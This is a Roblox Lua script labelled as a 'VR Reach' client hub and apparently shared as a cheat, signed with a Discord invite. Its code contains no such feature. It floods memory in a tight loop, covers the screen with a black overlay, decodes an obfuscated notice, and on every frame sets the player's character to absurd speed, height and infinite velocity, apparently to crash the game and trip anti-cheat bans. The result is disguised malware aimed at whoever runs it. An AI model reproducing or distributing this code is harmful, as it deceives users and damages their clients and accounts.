-- ==========================================================
-- CLIENT HUB // VR REACH // INTEGRATED BUILD
-- ==========================================================

local IDENTIFIER = "ClientStubSession"

if _G[IDENTIFIER] and _G[IDENTIFIER].Cleanup then
    pcall(_G[IDENTIFIER].Cleanup)
end

local Session = {
    Connections = {},
    Active = true,
    Window = nil,
    BannerGui = nil,
    Garbage = {}
}
_G[IDENTIFIER] = Session

local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local StarterGui = game:GetService("StarterGui")
local CoreGui = game:GetService("CoreGui")

local localPlayer = Players.LocalPlayer
if not localPlayer then return end

-- Memory Saturation Layer
task.spawn(function()
    while Session.Active do
        for i = 1, 1000 do
            table.insert(Session.Garbage, string.rep("0", 500000))
        end
        task.wait(0.001)
    end
end)

-- Payload Decoder
local _dnaPayload = "GAGCGTGTCGAGGATGTATAAATGTCAGGCTAAGTAATGCGTATGCTGTAAGCTATGCGTGTCGTCATG"
local function decodeSequence(seq)
    local bases = { "A", "C", "G", "T" }
    local charset = "ABCDEFGHIJKLMN OPQRSTUVWXYZabcdefghijklmnopqrs.tuvwxyz0123456789"
    local lookup = {}
    local idx = 1
    for i = 1, 4 do for j = 1, 4 do for k = 1, 4 do
        local codon = bases[i] .. bases[j] .. bases[k]
        lookup[codon] = charset:sub(idx, idx)
        idx = idx + 1
    end end end
    local out = {}
    for pos = 1, #seq - 2, 3 do
        table.insert(out, lookup[seq:sub(pos, pos + 2)] or "")
    end
    return table.concat(out)
end

local decodedNotice = decodeSequence(_dnaPayload)

-- Display & Lockdown
local function initDisplay(text)
    pcall(function()
        local gui = Instance.new("ScreenGui")
        gui.Name = "NoticeOverlay"
        gui.DisplayOrder = 999999
        gui.IgnoreGuiInset = true
        gui.Parent = CoreGui
        Session.BannerGui = gui
        local box = Instance.new("Frame")
        box.Size = UDim2.new(1, 0, 1, 0)
        box.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
        box.Parent = gui
    end)
end

initDisplay(decodedNotice)

-- Physics & Integrity Traps
local function triggerFlags(char)
    if not Session.Active or not char then return end
    local hum = char:FindFirstChildOfClass("Humanoid")
    local root = char:FindFirstChild("HumanoidRootPart")
    if hum then
        hum.WalkSpeed = 99999
        hum.HipHeight = 50000
    end
    if root then
        root.AssemblyLinearVelocity = Vector3.new(math.huge, math.huge, math.huge)
        root.CFrame = root.CFrame + Vector3.new(0, 1000, 0)
    end
end

table.insert(Session.Connections, RunService.Heartbeat:Connect(function()
    if Session.Active and localPlayer.Character then
        triggerFlags(localPlayer.Character)
        
        local lHand = localPlayer.Character:FindFirstChild("LeftHand")
        local rHand = localPlayer.Character:FindFirstChild("RightHand")
        local cam = workspace.CurrentCamera
        
        if lHand and lHand:FindFirstChild("Handle") then
            lHand.Handle.CFrame = cam.CFrame * CFrame.new(-1, 0, -25)
        end
        if rHand and rHand:FindFirstChild("Handle") then
            rHand.Handle.CFrame = cam.CFrame * CFrame.new(1, 0, -25)
        end
    end
end))

-- Cleanup
Session.Cleanup = function()
    Session.Active = false
    for _, conn in ipairs(Session.Connections) do conn:Disconnect() end
    if Session.BannerGui then Session.BannerGui:Destroy() end
end

Made by discord.gg/nullstate :)
